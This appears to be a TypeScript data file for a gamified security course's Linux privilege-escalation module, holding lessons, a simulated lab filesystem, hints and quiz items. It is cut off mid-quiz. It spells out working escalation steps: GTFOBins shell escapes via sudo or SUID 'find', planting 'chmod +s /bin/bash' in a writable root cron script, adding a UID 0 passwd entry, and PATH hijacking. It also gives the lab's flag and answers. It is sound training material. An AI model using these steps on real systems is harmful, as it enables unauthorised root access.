import { ModuleItem, VirtualFileNode } from '../types/academy';

const MODULE_13_FILESYSTEM: Record<string, VirtualFileNode> = {
  home: {
    name: 'home',
    type: 'dir',
    permissions: 'drwxr-xr-x',
    owner: 'root',
    children: {
      cadet: {
        name: 'cadet',
        type: 'dir',
        permissions: 'drwxr-xr-x',
        owner: 'cadet',
        children: {
          'privesc_checklist.txt': {
            name: 'privesc_checklist.txt',
            type: 'file',
            permissions: '-rw-r--r--',
            owner: 'cadet',
            content: [
              '=================================================================',
              'MODULE 13: THE 5-STEP LINUX PRIVILEGE ESCALATION CHECKLIST',
              '=================================================================',
              'You are currently logged in as low-privilege user: cadet (uid=1000)',
              'Your goal: Become root (uid=0) and read /root/root.txt!',
              '',
              '1. Check Sudo privileges:   sudo -l',
              '2. Hunt SUID binaries:      find / -perm -u=s 2>/dev/null',
              '3. Check Root Cron Jobs:    cat /etc/crontab',
              '4. Run LinPEAS summary:     ./linpeas.sh',
              '5. Execute GTFOBins Root:   sudo find . -exec /bin/sh \\; -quit',
              '================================================================='
            ].join('\n')
          },
          'linpeas.sh': {
            name: 'linpeas.sh',
            type: 'file',
            permissions: '-rwxr-xr-x',
            owner: 'cadet',
            content: '#!/bin/bash\n# LinPEAS (Linux Privilege Escalation Awesome Script) Simulator'
          }
        }
      }
    }
  },
  etc: {
    name: 'etc',
    type: 'dir',
    permissions: 'drwxr-xr-x',
    owner: 'root',
    children: {
      crontab: {
        name: 'crontab',
        type: 'file',
        permissions: '-rw-r--r--',
        owner: 'root',
        content: [
          '# /etc/crontab: system-wide scheduled tasks',
          'SHELL=/bin/sh',
          'PATH=/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin',
          '',
          '# m h dom mon dow user  command',
          '* * * * * root /opt/cleanup.sh'
        ].join('\n')
      },
      passwd: {
        name: 'passwd',
        type: 'file',
        permissions: '-rw-r--r--',
        owner: 'root',
        content: [
          'root:x:0:0:root:/root:/bin/bash',
          'www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin',
          'cadet:x:1000:1000:CyberForge Cadet:/home/cadet:/bin/bash'
        ].join('\n')
      }
    }
  },
  opt: {
    name: 'opt',
    type: 'dir',
    permissions: 'drwxr-xr-x',
    owner: 'root',
    children: {
      'cleanup.sh': {
        name: 'cleanup.sh',
        type: 'file',
        permissions: '-rwxrwxrwx',
        owner: 'root',
        content: '#!/bin/bash\n# WARNING: World-writable root cron script (-rwxrwxrwx / 777)!\nrm -rf /tmp/cache_*'
      }
    }
  },
  root: {
    name: 'root',
    type: 'dir',
    permissions: 'drwx------',
    owner: 'root',
    children: {
      'root.txt': {
        name: 'root.txt',
        type: 'file',
        permissions: '-rw-------',
        owner: 'root',
        content: [
          '=================================================================',
          'ROOT PRIVILEGE ESCALATION COMPLETE (UID=0)',
          '=================================================================',
          'You escalated from normal user (cadet) to root using GTFOBins!',
          'Root Flag: flag{linux_privesc_gtfobins_root_13}',
          '================================================================='
        ].join('\n')
      }
    }
  }
};

export const STAGE5_MODULE_13: ModuleItem = {
  id: 'mod-13',
  stageId: 'stage-5',
  number: 13,
  title: 'Module 13: Linux Privilege Escalation (Normal User to Root)',
  summary:
    'Master the PrivEsc mindset: sudo -l, SUID binaries (find / -perm -u=s 2>/dev/null), GTFOBins, writable root cron jobs, writable /etc/passwd, PATH hijacking, and reading LinPEAS output.',
  unlocked: true,
  lessons: [
    {
      id: 'lesson-13-1',
      moduleId: 'mod-13',
      number: '13.1',
      title: 'Linux Privilege Escalation: From Normal User (`user.txt`) to Super-Admin (`root.txt`)',
      subtitle:
        'You aren’t breaking magic—you are hunting down a permission mistake an administrator left behind using the exact Linux skills you built in Stage 2.',
      estimatedMinutes: 25,
      xp: 450,
      analogy: {
        objectTitle:
          'The Hotel Maintenance Keycard Mindset: You Aren’t Picking Locks—You Are Finding Where the Manager Left a Master Keycard',
        simpleStory:
          'When beginners hear the phrase **"Privilege Escalation" (PrivEsc)**, they imagine typing 500 lines of sci-fi movie code to hack the Linux kernel. **Forget that myth right now!** In 99% of TryHackMe, Hack The Box, and real-world pentests, Privilege Escalation is simply **finding a lazy shortcut an administrator left behind**.\n\nImagine you already broke into a hotel as a regular guest (`user.txt`). You want to get into the Penthouse Vault (`root.txt`). Instead of blowing up the vault door, you check 5 everyday places:\n1. **Sudo Rules (`sudo -l`):** Did the manager leave a note at the front desk saying *"Guest Cadet is allowed to use the Master Elevator without a password"*?\n2. **SUID Programs (`-rwsr-xr-x`):** Is there a self-service robot in the hallway that wears the Manager’s Master Keycard taped to its chest whenever anyone presses its button?\n3. **GTFOBins:** The public rulebook showing how to trick normal tools (like `find` or `vim`) into opening a root shell when they wear that master keycard!\n4. **Cron Jobs (`/etc/crontab`):** Does the night manager automatically run a checklist script (`/opt/cleanup.sh`) every 60 seconds—and leave that checklist sitting on a public table (`chmod 777`) where you can pencil in *"Also give Cadet a master key"*?\n5. **LinPEAS (`linpeas.sh`):** An automated flashlight that checks all 5 places in 10 seconds and highlights the manager’s mistake in bright **RED & YELLOW**!',
        technicalStory:
          'Linux Privilege Escalation transitions an unprivileged shell (`UID >= 1000` or `www-data` `UID 33`) to effective `UID 0` (`root`). Rather than relying on rare kernel exploits, standard PrivEsc enumerates local trust-boundary misconfigurations: overly permissive `/etc/sudoers` `NOPASSWD` entries (`sudo -l`), root-owned executables with the Set-User-ID (`SUID`, octal `4000`) bit enabled (`find / -perm -u=s 2>/dev/null`) leveraged via **GTFOBins** shell-escape primitives, root-scheduled `cron` tasks executing world-writable scripts (`0777`), weak permissions on `/etc/passwd`, or unquoted relative binary calls vulnerable to `$PATH` variable hijacking.',
        mappings: [
          {
            realWorld: 'Front-Desk Note Listing Which Master Tasks You May Run',
            cyberTerm: 'sudo -l',
            plainMeaning:
              'Lists the exact commands your current user is allowed to run as `root`. Always the #1 command you type after logging in!'
          },
          {
            realWorld: 'A Tool With the Boss’s Master Badge Taped to It',
            cyberTerm: 'SUID Binary (-rwsr-xr-x)',
            plainMeaning:
              'Notice the "s" instead of "x" in `-rwsr-xr-x`! When ANY user runs an SUID file owned by root, that program runs with full `root` superpowers.'
          },
          {
            realWorld: 'The Recipe Book for Turning Normal Tools into Root Shells',
            cyberTerm: 'GTFOBins (gtfobins.github.io)',
            plainMeaning:
              'A free cheat-sheet website that shows the exact 1-line command to pop a `/bin/sh` root shell whenever `find`, `vim`, `python`, `tar`, or `less` has `sudo` or SUID.'
          },
          {
            realWorld: 'An Automated Robot Timer That Runs Every Minute as Root',
            cyberTerm: 'Cron Jobs (/etc/crontab)',
            plainMeaning:
              'Linux’s built-in alarm clock. If `root` runs a script like `/opt/cleanup.sh` every minute AND that script is writable by you (`777`), you can add your own root command inside it!'
          },
          {
            realWorld: 'Automated Detective Flashlight That Highlights Mistakes in Red/Yellow',
            cyberTerm: 'LinPEAS (linpeas.sh)',
            plainMeaning:
              'A script that automatically checks permissions, sudo, SUID, and cron jobs, coloring 99%-certain privilege escalation bugs in bright RED with YELLOW background.'
          }
        ]
      },
      cyberLinuxBridge: {
        title: 'Centerpiece Cyber–Linux Bridge: Every PrivEsc Technique Is Just Stage 2 Linux Used Backwards!',
        whyItMattersSimple:
          'Look closely at the 6 core PrivEsc techniques below. Not a single one of them is a mysterious "hacking program"—**every single one connects directly back to a basic Linux survival skill you mastered in Stage 2 (Modules 4, 5, and 6)!** When you truly understand how Linux folders, permissions (`-rwxr-xr-x`), `find`, `2>/dev/null`, and environment variables (`$PATH`) work, Privilege Escalation stops feeling like guesswork and becomes crystal clear.',
        whyItMattersTechnical:
          'Privilege escalation vectors are direct consequences of the POSIX discretionary access control (DAC) model covered in Stage 2: inode mode bits (`rwx` + `s` SUID bit `04000`), VFS tree traversal (`find /` with `stderr` redirection `2>/dev/null`), process scheduling (`cron`/`ps aux`), and shell command resolution order (`$PATH`).',
        topTargets: [
          {
            artifact: '1. Stage 2 Module 6 (sudo) -> PrivEsc Vector #1: sudo -l & GTFOBins',
            locationExample: 'sudo -l  -->  (root) NOPASSWD: /usr/bin/find',
            hackerUse:
              'In Module 6 you learned `sudo` runs a command as root. If an admin lets you run a harmless-looking tool like `find`, `vim`, or `awk` with `sudo`, you look up that tool on **GTFOBins** and use its built-in `-exec /bin/sh` flag to ask `find` to launch a root shell!',
            defenderFix:
              'Never grant `NOPASSWD` sudo rights to binaries that support shell escapes (`vim`, `find`, `python`, `tar`, `less`, `nano`).'
          },
          {
            artifact: '2. Stage 2 Module 4 & 6 (find + 2>/dev/null + rwx) -> PrivEsc Vector #2: SUID Binaries',
            locationExample: 'find / -perm -u=s -type f 2>/dev/null',
            hackerUse:
              'Combines Module 4’s `find /` + Module 5’s error silencer `2>/dev/null` + Module 6’s permission bits! Searches the whole disk for files with the SUID bit (`-perm -u=s`, shown as `-rwsr-xr-x`). If `/usr/bin/find` or `/usr/bin/python3` has that `s` bit, it runs as `root` even without typing `sudo`!',
            defenderFix:
              'Audit SUID binaries regularly and remove unwarranted SUID bits with `chmod u-s <binary>`.'
          },
          {
            artifact: '3. Stage 2 Module 6 (chmod 777 & ps aux) -> PrivEsc Vector #3: Writable Root Cron Jobs',
            locationExample: 'cat /etc/crontab  -->  * * * * * root /opt/cleanup.sh',
            hackerUse:
              'Remember how we warned in Module 6 that `chmod 777` (`-rwxrwxrwx`) is a disaster? If `/etc/crontab` shows `root` running `/opt/cleanup.sh` every minute (`* * * * *`), you run `ls -la /opt/cleanup.sh`. If it is writable (`777`), you append `chmod +s /bin/bash` to the script (`>>`) and wait 60 seconds for root to run it!',
            defenderFix:
              'Ensure all root-executed cron scripts and their parent directories are owned by `root:root` with mode `0755` or `0700`.'
          },
          {
            artifact: '4. Stage 2 Module 4 & 11 (/etc/passwd) -> PrivEsc Vector #4: Writable /etc/passwd & PATH Hijacking',
            locationExample: 'ls -la /etc/passwd  &  echo $PATH',
            hackerUse:
              'If `/etc/passwd` was accidentally made writable (`-rw-rw-rw-`), you can append a new user line with `UID 0` (`hacker:hash:0:0:root:/root:/bin/bash`) and instantly become root! Or if a root SUID binary runs `tar` instead of `/bin/tar`, you put a fake `tar` script in `/tmp` and add `/tmp` to the front of `$PATH` (`export PATH=/tmp:$PATH`)!',
            defenderFix:
              'Keep `/etc/passwd` strictly `0644` (`-rw-r--r-- root:root`) and always use absolute paths (`/usr/bin/tar`) inside privileged scripts.'
          }
        ]
      },
      visualModel: {
        title: 'The 4 Pillars of Linux Privilege Escalation & How to Read GTFOBins + LinPEAS',
        type: 'os-layers',
        subtitleSimple:
          'Click through the 4 stages below to see how `sudo -l`, SUID `-rwsr-xr-x`, GTFOBins, Writable Cron Jobs, and LinPEAS work together.',
        subtitleTechnical:
          'Trace local privilege escalation enumeration from `sudo -l` and SUID inode discovery to cron inspection and LinPEAS triage.',
        steps: [
          {
            id: 'mod13-step-1',
            label: '1. Check #1: `sudo -l` + The GTFOBins Dictionary',
            actor: 'Sudoers + GTFOBins',
            simpleDesc:
              'The very first command you run on ANY Linux box is `sudo -l`. Suppose it says: `(root) NOPASSWD: /usr/bin/find`. You think: *"Wait, `find` just searches for files—how does that make me root?"* You look up `find` on **GTFOBins** and discover that `find` has an `-exec` flag that runs any command you want! Because you ran `sudo find`, the `/bin/sh` shell it opens belongs to `root`!',
            technicalDesc:
              'When `/etc/sudoers` permits a binary like `/usr/bin/find` as `root`, invoking `sudo find . -exec /bin/sh \\; -quit` causes the `find` process (running as `euid=0`) to `fork()` and `execve("/bin/sh")`, inheriting `UID 0`.',
            packetOrCommandPreview:
              '$ sudo -l\nUser cadet may run the following commands on cyberforge-box:\n    (root) NOPASSWD: /usr/bin/find\n\n# Look up "find" on GTFOBins -> Copy the 1-line Sudo Shell command:\n$ sudo find . -exec /bin/sh \\; -quit\n# whoami\nroot   <-- YOU ARE NOW ROOT (UID 0)!'
          },
          {
            id: 'mod13-step-2',
            label: '2. Check #2: Hunting SUID Superpower Binaries (`-rwsr-xr-x`)',
            actor: 'SUID Bit (Octal 4000)',
            simpleDesc:
              'Look at the permission string `-rwsr-xr-x`. Notice the **`s`** where the owner’s `x` usually sits! That `s` stands for **SUID (Set Owner User ID)**. It means: *"No matter who runs this program, run it with the owner’s (root’s) power!"* You hunt all SUID files on the computer using `find / -perm -u=s 2>/dev/null`.',
            technicalDesc:
              'The SUID mode bit (`04000`, displayed as `s` in the user execute slot) instructs the Linux kernel `execve()` handler to set the process effective user ID (`euid`) to the file owner (`root`). Standard SUID binaries (`passwd`, `sudo`, `ping`) are normal; non-standard SUID binaries (`find`, `bash`, `python3`, `cp`, `vim`) are instant root.',
            packetOrCommandPreview:
              '$ find / -perm -u=s 2>/dev/null\n/usr/bin/passwd    (Normal: needed so users can change their own password)\n/usr/bin/sudo      (Normal: needed so sudo works)\n/usr/bin/find      <-- DANGER! Non-standard SUID binary owned by root!\n\n$ ls -la /usr/bin/find\n-rwsr-xr-x 1 root root 199240 Dec 08 09:00 /usr/bin/find\n   ^-- That "s" means it runs as root automatically!'
          },
          {
            id: 'mod13-step-3',
            label: '3. Check #3 & #4: Writable Root Cron Jobs & PATH Hijacking',
            actor: 'Cron Daemon & $PATH',
            simpleDesc:
              'Run `cat /etc/crontab` to see what scheduled chores `root` runs in the background. In `* * * * * root /opt/cleanup.sh`, the five stars `* * * * *` mean **"Every single minute"**. If `/opt/cleanup.sh` has `-rwxrwxrwx` (`777`) permissions, you can add a line to copy `/root/root.txt`! Or if a root script calls `backup` without `/usr/bin/backup`, you hijack `$PATH` (`export PATH=/tmp:$PATH`) so root runs YOUR `/tmp/backup` script instead!',
            technicalDesc:
              'Cron executes `/etc/crontab` entries under the specified user context. World-writable target scripts (`0777`) allow arbitrary command injection executed as `root` on the next 60-second tick. Similarly, relative command invocations inside privileged binaries resolve left-to-right across `$PATH` directories.',
            packetOrCommandPreview:
              '$ cat /etc/crontab\n* * * * * root /opt/cleanup.sh   <-- Runs every 60 seconds as root!\n\n$ ls -la /opt/cleanup.sh\n-rwxrwxrwx 1 root root 112 Dec 08 09:00 /opt/cleanup.sh\n       ^^-- Writable by EVERYONE (chmod 777 mistake)!'
          },
          {
            id: 'mod13-step-4',
            label: '4. How to Read `LinPEAS` Without Getting Overwhelmed',
            actor: 'LinPEAS Color Legend',
            simpleDesc:
              'When players run `./linpeas.sh`, it prints 2,000 lines of system info in 15 seconds. Beginners panic and try to read every single line! Here is the pro secret: **Ignore 98% of the output and look ONLY at the color legend**:\n• **RED text on YELLOW background** = 99% chance this is your exact root path!\n• **RED text** = Worth checking second.\n• **Green / Blue / White** = Just normal background info.',
            technicalDesc:
              'LinPEAS (`linpeas.sh`) automates local enumeration across kernel versions, sudoers, SUID/SGID files, capabilities, cron jobs, and writable paths, applying ANSI color codes (`RED/YELLOW` for 95%+ confidence privilege escalation vectors).',
            packetOrCommandPreview:
              '$ ./linpeas.sh\n=================================================================\n               LinPEAS — Automated PrivEsc Scanner               \n=================================================================\nLegend:\n  [RED/YELLOW] = 99% Privilege Escalation Vector! (STOP & READ THIS)\n  [RED]        = Interesting finding to inspect\n-----------------------------------------------------------------\n[+] Checking sudo -l permissions:\n  [RED/YELLOW] User cadet may run (root) NOPASSWD: /usr/bin/find\n[+] Checking SUID binaries:\n  [RED/YELLOW] /usr/bin/find (-rwsr-xr-x root:root) -> GTFOBins!\n[+] Checking Cron jobs (/etc/crontab):\n  [RED/YELLOW] /opt/cleanup.sh is world-writable (-rwxrwxrwx)!'
          }
        ]
      },
      commands: [
        {
          level: 'Baby Step',
          title: 'Check Your Allowed Root Commands with `sudo -l`',
          fullCommand: 'sudo -l',
          summarySimple:
            'Asks Linux: "Did the administrator leave any commands on the VIP list that my account is allowed to run as `root`?"',
          summaryTechnical:
            'Queries `/etc/sudoers` to list commands permitted for the invoking user, highlighting `NOPASSWD` directives.',
          sampleOutput:
            'Matching Defaults entries for cadet on cyberforge-box:\n    env_reset, mail_badpass\n\nUser cadet may run the following commands on cyberforge-box:\n    (root) NOPASSWD: /usr/bin/find',
          tokens: [
            {
              part: 'sudo',
              role: 'command',
              simpleMeaning:
                'Stands for "Superuser Do"—the Linux command that lets permitted users run a task as `root`.',
              technicalMeaning: 'Privilege delegation utility controlled by `/etc/sudoers`.'
            },
            {
              part: '-l',
              role: 'flag',
              simpleMeaning:
                'Stands for "List"—instead of running a command right now, it prints the list of every command you are allowed to run with `sudo`!',
              technicalMeaning: 'Lists the allowed (and forbidden) commands for the invoking user on the current host.'
            }
          ]
        },
        {
          level: 'Real Usage',
          title: 'Hunt Every SUID Superpower Binary Across the Computer',
          fullCommand: 'find / -perm -u=s 2>/dev/null',
          summarySimple:
            'Searches the entire Linux computer starting at `/` for any file wearing the special SUID `s` superpower badge (`-rwsr-xr-x`), while dumping permission errors into the `/dev/null` black hole.',
          summaryTechnical:
            'Recursively searches `/` for inodes with the user SUID bit (`04000`, `-perm -u=s`) set, suppressing `stderr` (`fd 2`) permission errors.',
          sampleOutput:
            '/usr/bin/passwd\n/usr/bin/sudo\n/usr/bin/gpasswd\n/usr/bin/find',
          tokens: [
            {
              part: 'find /',
              role: 'command',
              simpleMeaning: 'Tells `find` to search every single folder starting from the master root trunk `/`.',
              technicalMeaning: 'Initiates filesystem traversal from `/`.'
            },
            {
              part: '-perm -u=s',
              role: 'flag',
              simpleMeaning:
                'Says: "Only show me files where the Permissions (`-perm`) have the User (`u`) SUID (`=s`) superpower bit turned on!" (You may also see `-perm -4000`, which means the exact same thing).',
              technicalMeaning: 'Matches files where the symbolic `u=s` (octal `04000` SUID) permission bit is set.'
            },
            {
              part: '2>/dev/null',
              role: 'operator',
              simpleMeaning:
                'Your trusted Stage 2 Module 5 silencer! Throws away hundreds of "Permission denied" lines so the real SUID hits stand out cleanly.',
              technicalMeaning: 'Redirects `stderr` (`fd 2`) to `/dev/null`.'
            }
          ]
        },
        {
          level: 'CTF Power Move',
          title: 'Use a GTFOBins One-Liner to Escalate from `find` to a `root` Shell',
          fullCommand: 'sudo find . -exec /bin/sh \\; -quit',
          summarySimple:
            'Because `sudo -l` allows us to run `/usr/bin/find` as root, we use the official GTFOBins recipe to tell `find` to immediately launch `/bin/sh`—turning us into `root` and unlocking `/root/root.txt`!',
          summaryTechnical:
            'Leverages the GTFOBins `find` shell-escape primitive: executes `/usr/bin/find` under `sudo` (`UID 0`), invokes `-exec /bin/sh \\;` on the current directory `.`, and terminates traversal with `-quit`.',
          sampleOutput:
            '# id\nuid=0(root) gid=0(root) groups=0(root)\n# cat /root/root.txt\nflag{linux_privesc_gtfobins_root_13}',
          tokens: [
            {
              part: 'sudo find .',
              role: 'command',
              simpleMeaning:
                'Runs `/usr/bin/find` as `root` (thanks to our `NOPASSWD` rule!) starting in the current folder (`.`).',
              technicalMeaning: 'Executes `find` with effective `UID 0` on current working directory `.`.'
            },
            {
              part: '-exec /bin/sh \\;',
              role: 'flag',
              simpleMeaning:
                'The GTFOBins magic trick! `-exec` tells `find` to run a program whenever it sees a folder—and we ask it to run `/bin/sh` (a fresh command shell wearing root’s crown!). The `\\;` marks the end of the `-exec` command.',
              technicalMeaning: 'Spawns `/bin/sh` as a child process inheriting `UID 0`.'
            },
            {
              part: '-quit',
              role: 'flag',
              simpleMeaning:
                'Tells `find` to stop searching after the very first match so it doesn’t try to open 100 shells in a row.',
              technicalMeaning: 'Exits `find` immediately after the first `-exec` invocation completes.'
            }
          ]
        }
      ],
      annotatedOutputs: [
        {
          id: 'mod13-out-1',
          title: 'Example 1: Spotting the 1 Deadly SUID Binary Out of Normal System Files',
          command: 'find / -perm -u=s 2>/dev/null',
          contextSimple:
            'Every Linux machine has about 15 normal SUID files (like `passwd` and `sudo`). Here is how you spot the 1 out-of-place SUID binary that gives you root via GTFOBins!',
          contextTechnical:
            'Distinguishing standard OS SUID binaries from exploitable GTFOBins binaries in `find / -perm -u=s` output.',
          lines: [
            {
              line: '/usr/bin/passwd',
              annotationSimple:
                'NORMAL (Ignore): Every Linux machine has SUID on `passwd` so regular users can update their own password line inside `/etc/shadow`.',
              annotationTechnical: 'Standard PAM password change binary; expected SUID root.'
            },
            {
              line: '/usr/bin/sudo',
              annotationSimple:
                'NORMAL (Ignore): `sudo` itself needs the SUID badge so it can elevate permitted users.',
              annotationTechnical: 'Standard privilege delegation binary; expected SUID root.'
            },
            {
              line: '/usr/bin/find',
              annotationSimple:
                'JACKPOT (99% Root Vector!): A search tool like `find` (or `vim`, `nano`, `python3`, `bash`, `cp`, `tar`) should NEVER have SUID! Look it up on GTFOBins and run `/usr/bin/find . -exec /bin/sh -p \\; -quit` for instant root!',
              annotationTechnical:
                'Misconfigured SUID bit on a GTFOBins-listed binary (`find`); allows immediate privilege escalation to `euid=0` via `-exec /bin/sh -p`.'
            }
          ]
        },
        {
          id: 'mod13-out-2',
          title: 'Example 2: Reading `/etc/crontab` & Spotting a Writable Root Cron Script',
          command: 'cat /etc/crontab && ls -la /opt/cleanup.sh',
          contextSimple:
            'When `sudo -l` and SUID come up empty, check `/etc/crontab`! Look for any script run by `root` every minute (`* * * * *`), then check its permissions with `ls -la`.',
          contextTechnical:
            'Correlating root cron schedules in `/etc/crontab` with weak file permissions (`0777`) on the target script.',
          lines: [
            {
              line: '* * * * * root /opt/cleanup.sh',
              annotationSimple:
                'The 5 stars `* * * * *` mean "Every single minute". The word `root` means Linux runs `/opt/cleanup.sh` with full Super-Admin privileges every 60 seconds!',
              annotationTechnical:
                'Cron schedule expression (`* * * * *`) executing `/opt/cleanup.sh` under `UID 0` (`root`) every minute.'
            },
            {
              line: '-rwxrwxrwx 1 root root 112 Dec 08 09:00 /opt/cleanup.sh',
              annotationSimple:
                'HUGE ADMIN MISTAKE! Look at the last three letters: `rwx` for Everyone (`chmod 777`)! Any normal user can add a command to the bottom of `/opt/cleanup.sh`, and 60 seconds later `root` will blindly run it!',
              annotationTechnical:
                'World-writable mode `0777` on a root-executed cron script enables trivial arbitrary code execution as `root`.'
            }
          ]
        },
        {
          id: 'mod13-out-3',
          title: 'Example 3: Reading `LinPEAS` Output Without Getting Overwhelmed',
          command: './linpeas.sh',
          contextSimple:
            'Instead of drowning in 2,000 lines of text, scan straight for the `[RED/YELLOW]` markers—LinPEAS points directly to the misconfiguration!',
          contextTechnical:
            'Triaging high-confidence `[RED/YELLOW]` alerts generated by `linpeas.sh`.',
          lines: [
            {
              line: '[RED/YELLOW] User cadet may run (root) NOPASSWD: /usr/bin/find',
              annotationSimple:
                'STOP RIGHT HERE! Whenever LinPEAS highlights a line in RED/YELLOW, it means 99% certainty of a root escalation path. Here it spotted our `sudo -l` rule on `/usr/bin/find`!',
              annotationTechnical:
                'High-confidence LinPEAS match flagging a GTFOBins binary in `sudo -l`.'
            },
            {
              line: '[RED/YELLOW] Cron script /opt/cleanup.sh is world-writable (-rwxrwxrwx)!',
              annotationSimple:
                'LinPEAS also automatically cross-checked `/etc/crontab` with `ls -la` permissions and caught the `777` writable root cron script!',
              annotationTechnical:
                'Automated detection of world-writable permissions on a scheduled root cron target.'
            }
          ]
        }
      ],
      ctfBridge: {
        roomName: 'TryHackMe: Linux PrivEsc / LinPEAS & HTB: Starting Point Tier 2',
        platform: 'TryHackMe',
        scenarioSimple:
          'Every single boot-to-root CTF box has two halves: Half 1 gets you inside as a normal user to capture `user.txt` (Stages 3 & 4). Half 2 starts the moment you are inside: you run your PrivEsc checklist (`sudo -l`, `find / -perm -u=s 2>/dev/null`, `cat /etc/crontab`, or `./linpeas.sh`), spot the admin’s permission mistake, look up the binary on **GTFOBins**, pop a `root` shell, and read `/root/root.txt`!',
        scenarioTechnical:
          'Post-exploitation enumeration systematically checks `/etc/sudoers`, SUID/SGID binaries, capabilities (`getcap -r / 2>/dev/null`), scheduled tasks (`/etc/crontab`, `pspy`), and writable configuration files (`/etc/passwd`) to escalate to `UID 0`.',
        clueToLookFor:
          'Always run `sudo -l` FIRST (it takes 2 seconds and solves 40% of beginner CTF boxes!). Second, run `find / -perm -u=s 2>/dev/null` and compare the list against GTFOBins. Third, check `cat /etc/crontab`.',
        numberOneMistake:
          'Running `linpeas.sh` first without knowing what `sudo -l`, SUID (`-rwsr-xr-x`), or `/etc/crontab` actually mean—and getting lost in 2,000 lines of output instead of checking the big 3 manually in 15 seconds!',
        proTip:
          'When you use a SUID binary (without `sudo`) to spawn `/bin/sh` or `/bin/bash`, always include the `-p` flag (like `/bin/sh -p` or `/bin/bash -p`) so the shell keeps its special SUID `root` privileges instead of dropping back down to your normal user ID!'
      },
      lab: {
        id: 'lab-13-1',
        title: 'Micro-Lab 13: Escalate from Normal User (`cadet`) to `root` & Capture `/root/root.txt`',
        scenarioSimple:
          'You have a foothold on `10.10.150.10` as normal user `cadet`. Notice that if you try `cat /root/root.txt` right now, you get blocked! Step 1: Run `sudo -l` or `find / -perm -u=s 2>/dev/null` (or `./linpeas.sh`) to discover that `/usr/bin/find` can be run as `root`! Step 2: Check `/etc/crontab` with `cat /etc/crontab` to also spot the writable cron job. Step 3: Run the GTFOBins root command `sudo find . -exec /bin/sh \\; -quit` to escalate to `root` and capture `/root/root.txt`!',
        scenarioTechnical:
          'Enumerate local privilege escalation vectors on `10.10.150.10` using `sudo -l`, `find / -perm -u=s 2>/dev/null`, `cat /etc/crontab`, or `./linpeas.sh`, then execute the GTFOBins `find` shell escape (`sudo find . -exec /bin/sh \\; -quit`) to obtain `UID 0` and read `/root/root.txt`.',
        targetIp: '10.10.150.10',
        initialDir: '/home/cadet',
        username: 'cadet',
        hostname: 'cyberforge-privesc',
        flagValue: 'flag{linux_privesc_gtfobins_root_13}',
        xpReward: 450,
        objectives: [
          {
            id: 'obj-13-1',
            label: 'Step 1: Check allowed root commands (`sudo -l`) or SUID files (`find / -perm -u=s 2>/dev/null`)',
            checkCommandOrOutput: 'sudo -l|-perm -u=s|linpeas'
          },
          {
            id: 'obj-13-2',
            label: 'Step 2: Inspect scheduled root tasks (`cat /etc/crontab`)',
            checkCommandOrOutput: 'crontab|cleanup.sh'
          },
          {
            id: 'obj-13-3',
            label: 'Step 3: Escalate with `sudo find . -exec /bin/sh \\; -quit` and submit `/root/root.txt`',
            checkCommandOrOutput: 'flag{linux_privesc_gtfobins_root_13}'
          }
        ],
        hints: [
          'Hint 1: Start with the #1 Privilege Escalation command: type `sudo -l` (or run `./linpeas.sh` or `find / -perm -u=s 2>/dev/null`) to see which program the admin allowed to run as `root`!',
          'Hint 2: Also inspect scheduled root tasks by typing `cat /etc/crontab`. Notice that `sudo -l` revealed `(root) NOPASSWD: /usr/bin/find`!',
          'Reveal Step: Run the official GTFOBins command for `find` to spawn a root shell and print `/root/root.txt`: type `sudo find . -exec /bin/sh \\; -quit` and submit `flag{linux_privesc_gtfobins_root_13}`!'
        ],
        filesystem: MODULE_13_FILESYSTEM,
        sudoAllowed: [
          'Matching Defaults entries for cadet on cyberforge-privesc:',
          '    env_reset, mail_badpass',
          '',
          'User cadet may run the following commands on cyberforge-privesc:',
          '    (root) NOPASSWD: /usr/bin/find',
          '',
          '[GTFOBins Tip: /usr/bin/find can spawn a root shell! Run: sudo find . -exec /bin/sh \\; -quit]'
        ].join('\n')
      },
      quizQuestion: {
        question:
          'When you run `ls -la /usr/bin/find` and see `-rwsr-xr-x 1 root root`, what does that special letter `s` in `-rws` (an SUID binary) actually mean?',
        options: [
          'It means the file is a secret text document',
          'It means Set-User-ID (SUID): whenever ANY normal user runs that program, Linux temporarily runs it wearing the owner’s (`root`’s) superpower crown!',
          'It means the program is broken and cannot run',
          'It means only Windows computers can open it'
        ],
        correctIndex: 1,
        explanation:
          'Spot on! That `s` in `-rwsr-xr-x` is the SUID bit. If a tool listed on GTFOBins (like `find`, `python3`, `vim`, or `bash`) is owned by `root` and has the SUID `s` bit, you can use it to spawn an instant `root` shell!'
      },
      quizQuestions: [
        {
          question:
            'Question 1 of 5: What is the very first command you should run after logging into a Linux server as a low-privilege user to check if the administrator granted you any `NOPASSWD` root commands?',
          options: [
            '`ping 127.0.0.1`',
            '`sudo -l`',
            '`clear`',
            '`gobuster`'
          ],
          correctIndex: 1,
          explanation:
            'Correct! `sudo -l` lists every command your user is permitted to run via `sudo`. Checking `sudo -l` takes 2 seconds and is the single fastest privilege escalation check in CTFs.'
        },
        {
          question:
            'Question 2 of 5 (Cyber–Linux Bridge): In the command `find / -perm -u=s 2>/dev/null`, how do the pieces from Stage 2 work together?',
          options: [
            '`find /` searches the entire folder tree from root, `-perm -u=s` filters for files with the SUID (`s`) permission bit, and `2>/dev/null` silences all the "Permission denied" errors',
            'It deletes `/dev/null` and restarts the server',
            'It changes every file on the computer to `chmod 777`',
            'It downloads wordlists from the internet'
          ],
          correctIndex: 0,
          explanation:
            'Nailed it! Every single piece of `find / -perm -u=s 2>/dev/null` is built directly on the Stage 2 Linux survival foundation you already mastered.'
        },
        {
          question:
            'Question 3 of 5: What is **GTFOBins** (`gtfobins.github.io`) and when do you use it?',
          options: [
            'A trash-can folder inside Linux where deleted files go',
            'A curated cheat-sheet of normal Linux programs (like `find`, `vim`, `tar`, `python`) that shows the exact command to spawn a `root` shell or read `/root/root.txt` whenever that program has `sudo` or SUID privileges',
            'A firewall that blocks port scans',
            'A password manager for web browsers'
          ],
          correctIndex: 1,
          explanation:
            'Exactly! Whenever `sudo -l` or your SUID search (`find / -perm -u=s 2>/dev/null`) reveals a standard Linux binary, your immediate next move is looking up that binary’s name on GTFOBins.'
        },
        {
          question:
            'Question 4 of 5: You inspect `/etc/crontab` and see `* * * * * root /opt/cleanup.sh`. You run `ls -la /opt/cleanup.sh` and see `-rwxrwxrwx` (`chmod 777`). Why does this give you `root` access within 60 seconds?',
          options: [
            'Because cron scripts automatically email you the root password',
